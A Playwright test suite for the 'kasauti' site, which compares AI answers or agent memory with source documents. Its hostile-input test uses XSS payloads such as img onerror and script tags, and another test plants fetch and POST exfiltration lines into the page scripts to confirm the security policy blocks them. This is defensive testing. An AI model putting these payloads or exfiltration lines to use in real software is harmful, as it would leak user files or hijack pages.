// The built site in Chromium, served from a sub-path as GitHub Pages does. Run `npm run build && node site/build.mjs` first.
import test, { after } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { createServer } from "node:http";
import { mkdtempSync, readFileSync, rmSync, statSync, truncateSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { meaningOf } from "@kasauti/core";
import { chromium } from "playwright";
import { serve } from "./serve.mjs";

const root = fileURLToPath(new URL("../..", import.meta.url)), at = (p) => join(root, p);
const browser = await chromium.launch().catch((error) => {
  if (process.env.CI) throw error; // a skipped suite must not look like a pass there
  return null;
});
const skip = browser ? false : "Chromium is not installed. Run `npx playwright install chromium`, or set PLAYWRIGHT_BROWSERS_PATH.";
const scratch = mkdtempSync(join(tmpdir(), "kasauti-site-")), site = await serve();
after(async () => { await browser?.close(); await site.close(); rmSync(scratch, { recursive: true, force: true }); });

const file = (name, content) => { const p = join(scratch, name); writeFileSync(p, content); return p; };
const kasauti = (...args) => { const r = spawnSync(process.execPath, ["packages/cli/dist/index.js", ...args], { cwd: root, encoding: "utf8", maxBuffer: 1e9 }); return { status: r.status, out: r.stdout + r.stderr, json: () => JSON.parse(r.stdout) }; };
const RENT = "site/samples/rent-agreement", LOAN = "examples/home-loan", LONG = { timeout: 60_000 };

/** A page that records every request, console problem and page error. */
async function open(path, { from = site, ...options } = {}) {
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, reducedMotion: "reduce", acceptDownloads: true, ...options });
  const page = await context.newPage(), problems = [], requests = [];
  context.on("request", (r) => requests.push({ method: r.method(), url: r.url(), body: r.postData() }));
  context.on("console", (m) => { if (["error", "warning"].includes(m.type())) problems.push(m.text()); });
  context.on("weberror", (e) => problems.push(e.error().message));
  await page.goto(from.url + path);
  return { page, problems, requests, context, close: () => context.close() };
}
/** Requests that a page which keeps files to itself must never make. */
const leaks = (requests, from = site) => requests.filter((r) => !/^(blob|data):/.test(r.url) && (r.method !== "GET" || r.body || !r.url.startsWith(from.url) || r.url.includes("?")));
const result = (page) => page.locator("#result-title").waitFor(LONG);
const text = async (page, selector) => (await page.locator(selector).innerText()).replace(/\s+/g, " ").trim();
async function save(page, name) {
  const [download] = await Promise.all([page.waitForEvent("download"), page.locator(`a[download="${name}"]`).click()]);
  return readFileSync(await download.path(), "utf8");
}
const pick = (page, task) => page.locator(`[name=task][value=${task}]`).check();
const check = (page) => page.getByRole("button", { name: "Check", exact: true }).click();
const chosen = (page, list) => page.locator(`#${list}-list li`);

test("answer samples: the page finds what the command line finds", { skip }, async () => {
  for (const [hash, dir] of [["rent-answer", RENT], ["loan-answer", LOAN]]) {
    const { page, problems, requests, close } = await open(`try.html#${hash}`);
    await result(page);
    const wanted = kasauti("check", `${dir}/answer.md`, "--sources", `${dir}/documents`, "--json").json();
    assert.ok(wanted.counts.ungrounded >= 1 && wanted.counts.grounded >= 3, "the control: the sample holds both kinds");
    assert.deepEqual(JSON.parse(await save(page, "kasauti-answer.json")), wanted);
    assert.match(await text(page, "#result-title"), new RegExp(`^${wanted.counts.ungrounded} of ${wanted.sentences.length} sentences`));
    assert.equal(await page.locator("#results .compare").count(), wanted.sentences.length);
    assert.equal(await page.locator("#results .compare").first().getByText("Unsupported").count(), 1, "what is unsupported comes first");
    assert.deepEqual([problems, leaks(requests)], [[], []]);
    await close();
  }
});

test("units, currencies and number words: same result as the command line, and only the figures it names are marked", { skip }, async () => {
  const { page, close } = await open("try.html#answer"), answer = "The rent is $38,500 a month.\nThe lock-in lasts 9 months.\nThe deposit is returned within 2 weeks.\nThe lock-in lasts six months.";
  await page.locator("#answer-text").fill(answer);
  await page.locator("#documents-input").setInputFiles(at(`${RENT}/documents/rent-agreement.txt`));
  await check(page);
  await result(page);
  const wanted = kasauti("check", file("units.md", answer), "--sources", `${RENT}/documents`, "--json").json();
  assert.deepEqual(wanted.counts, { weak: 2, ungrounded: 1, grounded: 1 }, "the control: the answer holds all three kinds");
  assert.deepEqual(JSON.parse(await save(page, "kasauti-answer.json")), wanted);
  assert.equal(await text(page, "#result-title"), "1 of 4 sentences states something that is in none of the documents. 2 more could not be confirmed.");
  assert.deepEqual(await page.locator("#results .m-missing").allInnerTexts(), ["9"]);
  for (const s of wanted.sentences) for (const r of s.reasons) assert.equal(await page.locator("#results .reasons").getByText(r, { exact: true }).count(), 1, r);
  await close();
});

test("a conclusion with a figure found in no source is explained in core's words", { skip }, async () => {
  const { page, close } = await open("try.html"), source = { document: "rent.txt" };
  const board = { entries: [{ id: "e1", type: "observation", content: "The rent is Rs 38,500 every month.", source }, { id: "a1", type: "analysis", content: "Moving elsewhere would probably cost 91,250 altogether.", source }] };
  await page.locator("#board-input").setInputFiles(file("unconfirmed.json", JSON.stringify(board)));
  await page.locator("#documents-input").setInputFiles(file("rent.txt", "The rent is Rs 38,500 every month."));
  await check(page);
  await result(page);
  const saved = JSON.parse(await save(page, "kasauti-certificate.json")), wanted = saved.entries[1];
  assert.equal(wanted.unconfirmed, true, "the control: core marks the conclusion");
  const row = page.locator("#results .compare").filter({ hasText: "91,250" });
  assert.ok((await row.innerText()).includes(meaningOf(wanted)));
  assert.match(await text(page, "#results"), /1 derived entry states a number or section found in no source/);
  await close();
});

test("the flagship sample gives the published counts and does not freeze the page", { skip }, async () => {
  const { page, problems, requests, close } = await open("try.html#memory");
  await page.evaluate(() => { let last = performance.now(); globalThis.longest = 0; setInterval(() => { const now = performance.now(); globalThis.longest = Math.max(globalThis.longest, now - last); last = now; }, 20); });
  await page.getByRole("button", { name: /^Credit agreement/ }).click();
  await page.locator("#step", { hasText: "Comparing 2,400 entries with 5 documents" }).waitFor(LONG);
  await result(page);
  const golden = JSON.parse(readFileSync(at("golden/assay_credit-agreement.json"), "utf8")), saved = JSON.parse(await save(page, "kasauti-certificate.json"));
  assert.equal(saved.entries.length, 2400);
  for (const [key, value] of Object.entries(golden.summary)) assert.deepEqual(saved.summary[key], value, key);
  // The sample loads text that is already extracted. Its size and hash must still be the Word file's, or nobody could match them to it.
  const real = JSON.parse(readFileSync(at("site/src/flagship-files.json"), "utf8")), texts = JSON.parse(readFileSync(at("golden/sources_credit-agreement.json"), "utf8"));
  assert.deepEqual(saved.sources, Object.keys(texts).sort().map((name) => ({ name, ...real[name], segments: texts[name].length })));
  for (const { sha256 } of saved.sources) assert.ok((await page.locator("#results").innerText()).includes(sha256));
  assert.match(await text(page, "#result-title"), new RegExp(`^${golden.summary.observations_ungrounded} of 2,044 remembered facts have no support`));
  const longest = await page.evaluate(() => globalThis.longest);
  assert.ok(longest > 0 && longest < 1000, `the page was busy for ${Math.round(longest)} ms at a stretch`);
  assert.deepEqual([problems, leaks(requests)], [[], []]);
  await close();
});

test("a board and documents from disk: same entries as the command line, and `kasauti verify` accepts the certificate", { skip }, async () => {
  const { page, problems, requests, close } = await open("try.html");
  await page.locator("#board-input").setInputFiles(at(`${LOAN}/board/state.json`));
  await page.locator("#documents-input").setInputFiles(["sanction-letter.txt", "valuation-report.md"].map((f) => at(`${LOAN}/documents/${f}`)));
  assert.equal(await chosen(page, "documents").count(), 2);
  await check(page);
  await result(page);
  const wanted = kasauti("assay", `${LOAN}/board/state.json`, "--sources", `${LOAN}/documents`, "--json").json(), json = await save(page, "kasauti-certificate.json"), saved = JSON.parse(json);
  assert.deepEqual([saved.entries, saved.summary, saved.sources], [wanted.entries, wanted.summary, wanted.sources]);
  const args = [`${LOAN}/board/state.json`, "--sources", `${LOAN}/documents`];
  const verify = kasauti("verify", file("certificate.json", json), ...args);
  assert.equal(verify.status, 0, verify.out);
  assert.notEqual(kasauti("verify", file("changed.json", json.replace('"ungrounded"', '"grounded"')), ...args).status, 0, "the control: a changed certificate is refused");
  assert.match(await save(page, "kasauti-certificate.md"), /24,250/);
  assert.match(await save(page, "kasauti-report.html"), /^<!doctype html>/i);
  assert.deepEqual([problems, leaks(requests)], [[], []]);
  await close();
});

test("the full report opens from the page and its script runs under the page's policy", { skip }, async () => {
  const { page, problems, context, close } = await open("try.html#home-loan");
  await result(page);
  const [report] = await Promise.all([context.waitForEvent("page"), page.getByRole("link", { name: "Open the full report" }).click()]);
  await report.locator("canvas[data-state=settled]").first().waitFor(LONG);
  assert.match(await report.locator("body").innerText(), /remembered facts/);
  assert.deepEqual(problems, []);
  await close();
});

test("a board that stores its documents needs none, and a swarm snapshot without documents says what to add", { skip }, async () => {
  const { page, close } = await open("try.html");
  await page.locator("#board-input").setInputFiles(at(`${LOAN}/board/state.json`));
  await check(page);
  await result(page);
  assert.match(await text(page, "#result-title"), /^2 of 7 remembered facts/);
  await page.locator("#board-input").setInputFiles(at("golden/board_credit-agreement.json"));
  await check(page);
  await page.locator("#problem", { hasText: "A swarm snapshot holds no document text. Add the documents that the agent read." }).waitFor(LONG);
  assert.equal(await page.locator("#results > *").count(), 0, "no earlier result stays beside an error");
  assert.equal(await page.evaluate(() => document.activeElement.id), "documents-input");
  await close();
});

test("each thing that can go wrong says what to do next, and focus moves to the field", { skip }, async () => {
  const { page, problems, close } = await open("try.html");
  const says = async (message, field) => { await page.locator("#problem", { hasText: message }).waitFor(LONG); if (field) assert.equal(await page.evaluate(() => document.activeElement.id), field); };
  await check(page);
  await says("Choose the board file first", "board-input");
  await page.locator("#board-input").setInputFiles(file("cut-off.json", '{"entries": ['));
  await check(page);
  await says("cut-off.json is not valid JSON. Export or save it again.", "board-input");
  await page.locator("#board-input").setInputFiles(file("other.json", '{"hello": 1}'));
  await check(page);
  await says("entries", "board-input");
  await pick(page, "answer");
  assert.equal(await page.locator("#problem").innerText(), "", "a new task starts clean");
  await check(page);
  await says("Paste the answer first", "answer-text");
  await page.locator("#answer-text").fill("The rent is 38,500 a month.");
  await check(page);
  await says("Add the documents", "documents-input");

  const big = file("big.txt", "");
  truncateSync(big, 51 * 1024 * 1024); // sparse
  await page.locator("#documents-input").setInputFiles([big, file("photo.heic", "x"), file("torn.docx", "not a zip"), at("packages/extract/test/fixtures/image-only.pdf")]);
  assert.match(await chosen(page, "documents").filter({ hasText: "big.txt" }).innerText(), /50 MB/);
  assert.match(await chosen(page, "documents").filter({ hasText: "photo.heic" }).innerText(), /not supported/);
  await check(page);
  await says("No document could be read, so nothing was checked.", "documents-input");
  await page.locator("#documents-input").setInputFiles(at(`${RENT}/documents/rent-agreement.txt`));
  await check(page);
  await result(page);
  const caution = await text(page, ".caution");
  for (const name of ["big.txt", "photo.heic", "torn.docx", "image-only.pdf"]) assert.ok(caution.includes(name), `${name} is named in front of the results: ${caution}`);
  assert.ok(await page.evaluate(() => document.querySelector(".caution").compareDocumentPosition(document.querySelector("#results .compare")) & 4), "the warning stands before the results");
  await page.getByRole("button", { name: "Remove big.txt" }).click();
  assert.equal(await chosen(page, "documents").count(), 4);
  await page.locator("#documents-input").setInputFiles(at(`${RENT}/documents/rent-agreement.txt`));
  await says("There was already a document called rent-agreement.txt.");
  assert.deepEqual(problems, []);
  await close();
});

test("nothing unsupported, and nothing to check, are said plainly", { skip }, async () => {
  const { page, close } = await open("try.html#answer");
  await page.locator("#documents-input").setInputFiles(at(`${RENT}/documents/rent-agreement.txt`));
  const ask = async (answer) => { await page.locator("#answer-text").fill(answer); await check(page); await result(page); return text(page, "#result-title"); };
  assert.equal(await ask("The rent is ₹38,500 a month, to be paid on or before the 5th day of the month."), "Every sentence that can be checked is supported by a passage.");
  assert.equal(await ask("The rent is $38,500 a month."), "1 of 1 sentence could not be confirmed from the documents. Check it yourself.", "a figure in another currency is not called supported");
  assert.match(await ask("Hello there."), /^Nothing in this answer could be checked/);
  await pick(page, "memory");
  await page.locator("#board-input").setInputFiles(file("empty-board.json", JSON.stringify({ entries: [] })));
  await check(page);
  await result(page);
  assert.match(await text(page, ".caution"), /check/);
  await close();
});

test("a PDF is read in the worker, and its reader loads only then", { skip }, async () => {
  const { page, problems, requests, close } = await open("try.html#rent-answer");
  await result(page);
  const reader = () => requests.filter((r) => /\/pdf[.-]/.test(r.url)).length;
  assert.equal(reader(), 0);
  await page.locator("#documents-input").setInputFiles(at("packages/extract/test/fixtures/chromium.pdf"));
  await check(page);
  await page.locator(".lead", { hasText: "Compared with 2 documents" }).waitFor(LONG);
  assert.ok(reader() >= 1, "the control: the reader's file is recognised when it loads");
  assert.equal(await page.locator(".caution").count(), 0);
  assert.deepEqual([problems, leaks(requests)], [[], []]);
  await close();
});

test("hostile names and content stay text", { skip }, async () => {
  const { page, problems, requests, close } = await open("try.html");
  const attack = `<img src=x onerror="document.title='owned'"><script>document.title='owned'</script>`, name = "<img src=x onerror=document.title='owned'>.txt";
  const entry = (id, content) => ({ id, type: "observation", content, source_document: name, source_section: attack, confidence: 0.9, supports: [] });
  await page.locator("#board-input").setInputFiles({ name: `${attack.replaceAll("/", "")}.json`, mimeType: "application/json", buffer: Buffer.from(JSON.stringify({ entries: [entry(attack, `${attack} The fee is $98,765. \u202Egnp.exe`), entry("__proto__", "The fee is $12.")] })) });
  await page.locator("#documents-input").setInputFiles([{ name, mimeType: "text/plain", buffer: Buffer.from(`${attack} The fee is $12.\n\njavascript:alert(1)`) }]);
  await check(page);
  await result(page);
  const shown = await page.locator("#results").innerText();
  assert.ok(shown.includes("onerror"), "the control: the hostile text did reach the page");
  assert.ok(!shown.includes("\u202E"), "characters that reorder text are shown, not obeyed");
  assert.equal(await page.locator("#results img, #results script, form img, form script").count(), 0);
  assert.notEqual(await page.title(), "owned");
  await pick(page, "answer");
  await page.locator("#answer-text").fill(`${attack} The fee is $98,765.`);
  await check(page);
  await page.locator("#results .compare").first().waitFor(LONG);
  assert.equal(await page.locator("#results img, #results script").count(), 0);
  assert.notEqual(await page.title(), "owned");
  assert.deepEqual([problems, leaks(requests)], [[], []]);
  await close();
});

test("files stay in the tab: the policy blocks another host, and the request audit sees an upload", { skip }, async (t) => {
  const hits = [], other = createServer((req, res) => { hits.push(req.url); res.writeHead(200, { "access-control-allow-origin": "*" }).end("ok"); });
  await new Promise((r) => other.listen(0, "127.0.0.1", r));
  t.after(() => { other.closeAllConnections(); other.close(); }); // an open server would keep a failed run from ending
  const away = `http://127.0.0.1:${other.address().port}/`;
  const planted = async (edit) => { const s = await serve(edit); t.after(() => s.close()); return s; };
  // The same planted line runs in the page and in the worker that reads the files.
  for (const where of ["try.js", "worker.js"]) {
    const line = `fetch("${away}?from=${where}").catch(() => {}); fetch(new URL("samples/upload", self.location.origin + "/kasauti-ai/"), { method: "POST", body: "the reader's file" }).catch(() => {});`;
    const from = await planted((name, body) => (name === where ? `${line}\n${body}` : body));
    const { page, requests, close } = await open("try.html#rent-answer", { from });
    await result(page);
    assert.deepEqual(hits, [], `${where}: a request to another host is blocked`);
    assert.ok(from.seen.some((r) => r.method === "POST"), `the control: the planted line ran in ${where}`);
    assert.ok(leaks(requests, from).some((r) => r.method === "POST"), `${where}: the audit used in the other tests sees an upload`);
    await close();
  }
  const free = await planted((name, body) => (name === "worker.js" ? `fetch("${away}?free").catch(() => {});\n${body}` : name === "try.html" ? String(body).replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, "") : body));
  const { page, close } = await open("try.html#rent-answer", { from: free });
  await result(page);
  assert.deepEqual(hits, ["/?free"], "the control: without the policy the same line does reach the other host");
  await close();
});

test("a sample can be run and saved with the keyboard alone", { skip }, async () => {
  const { page, close } = await open("try.html");
  const focused = () => page.evaluate(() => { const e = document.activeElement, r = e.getBoundingClientRect(); return { text: (e.labels?.[0] ?? e).innerText?.trim() ?? "", outlined: getComputedStyle(e).outlineStyle !== "none" || !!e.closest(".drop"), seen: r.bottom > 0 && r.top < innerHeight }; });
  async function tabTo(wanted) {
    for (let i = 0; i < 40; i++) {
      await page.keyboard.press("Tab");
      const f = await focused();
      assert.ok(f.outlined && f.seen, `focus is visible on “${f.text}”`);
      if (wanted.test(f.text)) return;
    }
    assert.fail(`${wanted} was not reached`);
  }
  await tabTo(/^An agent's memory/);
  await page.keyboard.press("ArrowRight");
  await tabTo(/^Rent agreement/);
  await page.keyboard.press("Enter");
  await result(page);
  assert.equal(await page.evaluate(() => document.activeElement.id), "result-title", "focus lands on the result");
  await tabTo(/^Save the result/);
  const [download] = await Promise.all([page.waitForEvent("download"), page.keyboard.press("Enter")]);
  assert.equal(download.suggestedFilename(), "kasauti-answer.json");
  await close();
});

test("a link to the answer task opens at the top of the page", { skip }, async () => {
  const { page, close } = await open("try.html#answer", { viewport: { width: 390, height: 844 } });
  await page.locator("#answer-text").waitFor();
  assert.equal(await page.locator("[name=task][value=answer]").isChecked(), true);
  assert.equal(await page.evaluate(() => scrollY), 0);
  await close();
});

test("on a phone, progress and problems are on screen when they appear", { skip }, async () => {
  const { page, close } = await open("try.html", { viewport: { width: 390, height: 700 } });
  const onScreen = (id) => page.evaluate((i) => { const r = document.getElementById(i).getBoundingClientRect(); return r.height > 0 && r.top >= 0 && r.bottom <= innerHeight; }, id);
  await page.getByRole("button", { name: /^Credit agreement/ }).click();
  await page.locator("#step", { hasText: "Comparing" }).waitFor(LONG);
  assert.equal(await onScreen("progress"), true);
  await page.getByRole("button", { name: "Stop" }).click();
  await page.getByRole("button", { name: /^Remove credit/ }).click();
  await page.evaluate(() => scrollTo(0, 0));
  await page.evaluate(() => document.getElementById("check").requestSubmit());
  await page.locator("#problem", { hasText: "Choose the board file first" }).waitFor();
  assert.equal(await onScreen("problem"), true);
  await close();
});

test("a run can be stopped, and progress and results are announced", { skip }, async () => {
  const { page, close } = await open("try.html");
  await page.evaluate(() => { globalThis.said = []; new MutationObserver(() => globalThis.said.push(document.getElementById("status").textContent)).observe(document.getElementById("status"), { childList: true }); });
  await page.getByRole("button", { name: /^Credit agreement/ }).click();
  await page.locator("#step", { hasText: "Comparing" }).waitFor(LONG);
  const [running] = page.workers(), ended = running.waitForEvent("close", { timeout: 5000 });
  await page.getByRole("button", { name: "Stop" }).click();
  await ended;
  assert.equal(await page.locator("#status").textContent(), "Stopped");
  assert.equal(await page.locator("#progress").isHidden(), true);
  await page.getByRole("button", { name: "Home loan, a small board" }).click();
  await result(page);
  assert.match(await text(page, "#result-title"), /^2 of 7/, "the stopped run does not come back");
  const said = await page.evaluate(() => globalThis.said);
  assert.ok(said.includes("Checking") && /^2 of 7 remembered facts/.test(said.at(-1)), said.join(" | "));
  await close();
});

test("every control has a name, every page its landmarks, one main heading and no skipped level", { skip }, async () => {
  for (const path of ["index.html", "results.html", "try.html", "try.html#rent-answer", "try.html#home-loan"]) {
    const { page, close } = await open(path);
    if (path.includes("#")) await result(page);
    const found = await page.evaluate(() => ({
      landmarks: ["header", "nav", "main", "footer"].map((t) => document.querySelectorAll(`body > ${t}, header ${t}`).length), h1: document.querySelectorAll("h1").length, lang: document.documentElement.lang,
      levels: [...document.querySelectorAll("h1,h2,h3,h4")].filter((e) => e.checkVisibility()).map((e) => Number(e.tagName[1])),
      nameless: [...document.querySelectorAll("a,button,input,textarea,canvas,table")].filter((e) => e.checkVisibility() && !(e.innerText?.trim() || e.labels?.length || e.getAttribute("aria-label") || e.getAttribute("aria-labelledby") || e.querySelector("caption"))).map((e) => e.outerHTML.slice(0, 90)),
      small: [...document.querySelectorAll("button, nav a, .button, input:not([type=radio])")].filter((e) => e.checkVisibility() && e.getBoundingClientRect().height < 43.5).map((e) => e.outerHTML.slice(0, 90)),
      twice: [...document.querySelectorAll("[id]")].map((e) => e.id).filter((id, i, all) => all.indexOf(id) !== i),
    }));
    assert.deepEqual([found.landmarks, found.h1, found.lang, found.nameless, found.small, found.twice], [[1, 1, 1, 1], 1, "en", [], [], []], path);
    found.levels.reduce((before, level) => (assert.ok(level <= before + 1, `${path}: h${before} is followed by h${level}`), level));
    await close();
  }
});

test("no page scrolls sideways, at any width, at twice the text size, in light or dark", { skip }, async () => {
  let seen = 0;
  for (const path of ["index.html", "results.html", "try.html", "try.html#answer", "try.html#rent-answer", "try.html#home-loan"]) {
    const { page, problems, close } = await open(path);
    if (/#(rent|home)/.test(path)) await result(page);
    for (const size of ["100%", "200%"]) for (const width of [320, 390, 768, 1440]) {
      await page.setViewportSize({ width, height: 800 });
      await page.evaluate((s) => { document.documentElement.style.fontSize = s; }, size);
      const over = await page.evaluate(() => [document.documentElement.scrollWidth - document.documentElement.clientWidth,
        [...document.querySelectorAll("main *, header *, footer *")].filter((e) => e.checkVisibility() && !e.closest(".unseen, .scroll, .table") && e.getBoundingClientRect().right > innerWidth + 1).slice(0, 3).map((e) => e.outerHTML.slice(0, 80))]);
      assert.deepEqual(over, [0, []], `${path} at ${width}px, text ${size}`);
      seen++;
    }
    assert.deepEqual(problems, []);
    await close();
  }
  assert.equal(seen, 48);
});

test("text has enough contrast in light and dark", { skip }, async () => {
  for (const colorScheme of ["light", "dark"]) for (const path of ["index.html", "results.html", "try.html", "try.html#rent-answer", "try.html#home-loan"]) {
    const { page, close } = await open(path, { colorScheme });
    if (path.includes("#")) await result(page);
    const measure = () => page.evaluate(() => {
      const pen = document.createElement("canvas").getContext("2d", { willReadFrequently: true });
      const rgba = (c) => { pen.clearRect(0, 0, 1, 1); pen.fillStyle = c; pen.fillRect(0, 0, 1, 1); return [...pen.getImageData(0, 0, 1, 1).data]; };
      const light = (c) => c.slice(0, 3).map((v) => { v /= 255; return v <= 0.04045 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4; }).reduce((s, v, i) => s + v * [0.2126, 0.7152, 0.0722][i], 0);
      const low = []; let count = 0;
      for (const e of document.querySelectorAll("body *")) {
        if (!e.checkVisibility() || e.closest(".unseen, svg, noscript") || ![...e.childNodes].some((n) => n.nodeType === 3 && n.data.trim())) continue;
        let ground = e; while (ground && rgba(getComputedStyle(ground).backgroundColor)[3] < 255) ground = ground.parentElement;
        const style = getComputedStyle(e), under = rgba(getComputedStyle(ground ?? document.documentElement).backgroundColor), ink = rgba(style.color), alpha = ink[3] / 255;
        const [a, b] = [light(under.map((v, i) => ink[i] * alpha + v * (1 - alpha))), light(under)], ratio = (Math.max(a, b) + 0.05) / (Math.min(a, b) + 0.05);
        count++;
        if (ratio < (parseFloat(style.fontSize) >= 24 ? 3 : 4.5)) low.push(`${ratio.toFixed(2)} ${e.outerHTML.slice(0, 80)}`);
      }
      return { low, count };
    });
    const { low, count } = await measure();
    assert.ok(count > 20, `${path}: ${count} pieces of text measured`);
    assert.deepEqual(low, [], `${path}, ${colorScheme}`);
    if (path === "index.html") {
      await page.evaluate(() => { document.querySelector("h1").style.color = getComputedStyle(document.body).backgroundColor; });
      assert.equal((await measure()).low.length >= 1, true, "the control: text that cannot be seen is found");
    }
    await close();
  }
});

test("pages work without reduced motion, without scripts, and stay under 500 KB", { skip }, async () => {
  for (const path of ["index.html", "results.html", "try.html", "try.html#rent-answer"]) { // the last one also loads what a check needs
    const { page, problems, requests, close } = await open(path, { reducedMotion: "no-preference" });
    if (path.includes("#")) await result(page);
    if (path === "index.html") await page.locator("#slab canvas[data-state=settled]").waitFor(LONG);
    await page.evaluate(() => document.fonts.ready);
    const sizes = requests.filter((r) => !/^blob:|\/samples\//.test(r.url)).map((r) => new URL(r.url).pathname.replace("/kasauti-ai/", "")).map((p) => statSync(at(`site/dist/${p || "index.html"}`)).size), total = sizes.reduce((a, b) => a + b, 0);
    assert.ok(sizes.length >= 3 && total > 50_000 && total < 500_000, `${path}: ${sizes.length} files, ${total} bytes`);
    assert.deepEqual([problems, leaks(requests)], [[], []]);
    await close();
  }
  const { page, close } = await open("try.html", { javaScriptEnabled: false });
  assert.match(await page.locator("main").innerText(), /needs JavaScript/);
  assert.equal(await page.locator("form").isVisible(), false);
  await close();
});
